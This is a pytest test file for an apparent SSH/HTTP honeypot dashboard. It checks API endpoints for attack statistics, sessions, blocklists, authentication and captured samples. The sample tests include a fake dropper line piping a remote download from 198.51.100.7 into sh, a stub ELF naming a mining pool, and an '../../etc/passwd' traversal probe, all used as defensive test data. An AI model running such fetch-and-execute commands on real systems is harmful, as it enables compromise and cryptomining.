from __future__ import annotations

from dataclasses import replace

import pytest
from fastapi.testclient import TestClient

from beeflag.api import create_app
from beeflag.simulate import SENSOR, Simulator, purge


@pytest.fixture
def seeded(settings, store):
    Simulator(store, seed=7, actors=80).backfill(days=3, visits_per_day=150)
    return store


@pytest.fixture
def client(settings, seeded, tmp_path):
    app = create_app(replace(settings, dashboard_dir=tmp_path / "no-dashboard"), enrich=False)
    with TestClient(app) as c:
        yield c


def test_overview_and_stats(client):
    data = client.get("/api/overview", params={"range": "7d"}).json()
    current = data["current"]
    assert current["login_attempts"] > 100
    assert current["unique_ips"] > 10
    assert current["countries"] > 5
    assert current["http_requests"] > 10

    timeline = client.get("/api/timeline", params={"range": "24h"}).json()
    assert len(timeline["points"]) in (24, 25)
    assert sum(p["ssh_logins"] for p in timeline["points"]) > 0

    geo = client.get("/api/geo", params={"range": "7d"}).json()
    assert geo["countries"][0]["events"] >= geo["countries"][-1]["events"]
    assert all(p["lat"] is not None for p in geo["points"])

    creds = client.get("/api/credentials", params={"range": "7d"}).json()
    assert creds["usernames"][0]["value"] == "root"
    assert creds["client_versions"]

    commands = client.get("/api/commands", params={"range": "7d"}).json()
    assert {t["value"] for t in commands["tags"]} >= {"recon", "download"}
    assert all(d["url"].startswith("http") for d in commands["downloads"])

    http = client.get("/api/http/stats", params={"range": "7d"}).json()
    assert any(t["value"] == "env-file" for t in http["tags"])
    assert len(client.get("/api/heatmap").json()) > 20
    assert client.get("/api/asns", params={"range": "7d"}).json()[0]["as_org"]


def test_bad_range_is_rejected(client):
    assert client.get("/api/overview", params={"range": "2y"}).status_code == 422


def test_sessions_and_detail(client):
    page = client.get("/api/sessions", params={"success": True, "has_commands": True}).json()
    assert page["total"] > 0
    session = page["items"][0]
    assert session["login_success"] == 1 and session["country_code"]
    detail = client.get(f"/api/sessions/{session['id']}").json()
    assert detail["auth"][-1]["success"] == 1
    assert detail["commands"] and isinstance(detail["commands"][0]["tags"], list)
    assert client.get("/api/sessions/does-not-exist").status_code == 404


def test_http_requests_ips_and_events(client):
    page = client.get("/api/http/requests", params={"tag": "env-file"}).json()
    assert page["total"] > 0 and all("env-file" in i["tags"] for i in page["items"])
    detail = client.get(f"/api/http/requests/{page['items'][0]['id']}").json()
    assert isinstance(detail["headers"], dict)

    ips = client.get("/api/ips", params={"sort": "events"}).json()
    top = ips["items"][0]
    assert top["events"] >= ips["items"][-1]["events"]
    profile = client.get(f"/api/ips/{top['ip']}").json()
    assert profile["activity"] and profile["event_types"]
    assert profile["ssh_sessions"] >= len(profile["sessions"])
    assert 0 <= profile["logged_in_sessions"] <= profile["ssh_sessions"]

    events = client.get("/api/events", params={"limit": 50, "type": "ssh.auth"}).json()
    assert len(events["items"]) == 50 and events["next_before_id"]
    assert all(e["type"] == "ssh.auth" for e in events["items"])
    older = client.get("/api/events", params={"limit": 50,
                                              "before_id": events["next_before_id"]}).json()
    assert older["items"][0]["id"] < events["next_before_id"]


def test_blocklist(client):
    text = client.get("/api/blocklist.txt").text
    lines = [ln for ln in text.splitlines() if not ln.startswith("#")]
    assert lines and all(ln.count(".") == 3 for ln in lines)


def test_basic_auth(settings, seeded, tmp_path):
    app = create_app(replace(settings, dashboard_password="s3cret",
                             dashboard_dir=tmp_path / "none"), enrich=False)
    with TestClient(app) as c:
        assert c.get("/api/health").status_code == 200
        assert c.get("/api/meta").status_code == 401
        assert c.get("/api/meta", auth=("admin", "wrong")).status_code == 401
        assert c.get("/api/meta", auth=("admin", "s3cret")).json()["events"] > 0


def test_purge_removes_simulated_rows(seeded):
    assert purge(seeded) > 0
    db = seeded.conn
    assert db.execute("SELECT COUNT(*) FROM events WHERE sensor = ?", (SENSOR,)).fetchone()[0] == 0
    assert db.execute("SELECT COUNT(*) FROM ips").fetchone()[0] == 0


def test_samples(client, seeded, settings):
    from beeflag.sensors.uploads import save_sample

    script = b"#!/bin/sh\ncurl -s http://198.51.100.7/x | sh\n"
    elf = b"\x7fELF\x02\x01\x01" + b"\0" * 40 + b"stratum+tcp://pool.example:3333\0" + b"\x01" * 64
    for data, path in ((script, "(stdin script)"), (elf, "/var/tmp/kit")):
        sha = save_sample(settings.data_dir, data)
        seeded.record_ssh_upload("s1", SENSOR, "203.0.113.9", 4000, path=path, size=len(data),
                                 sha256=sha, method="sftp", command=f"sftp> put {path}")
    listing = client.get("/api/samples").json()
    kinds = {i["path"]: i["kind"] for i in listing["items"]}
    assert kinds["(stdin script)"] == "script" and kinds["/var/tmp/kit"] == "elf"
    assert listing["unique"] == 2

    sha_script = save_sample(settings.data_dir, script)
    detail = client.get(f"/api/samples/{sha_script}").json()
    assert detail["kind"] == "script" and "curl -s" in detail["text"]
    detail = client.get(f"/api/samples/{save_sample(settings.data_dir, elf)}").json()
    assert detail["hexdump"].startswith("00000000  7f 45 4c 46")
    assert any("stratum+tcp" in s for s in detail["interesting"])

    assert client.get("/api/samples/../../etc/passwd").status_code == 404
    assert client.get("/api/samples/" + "0" * 64).status_code == 404
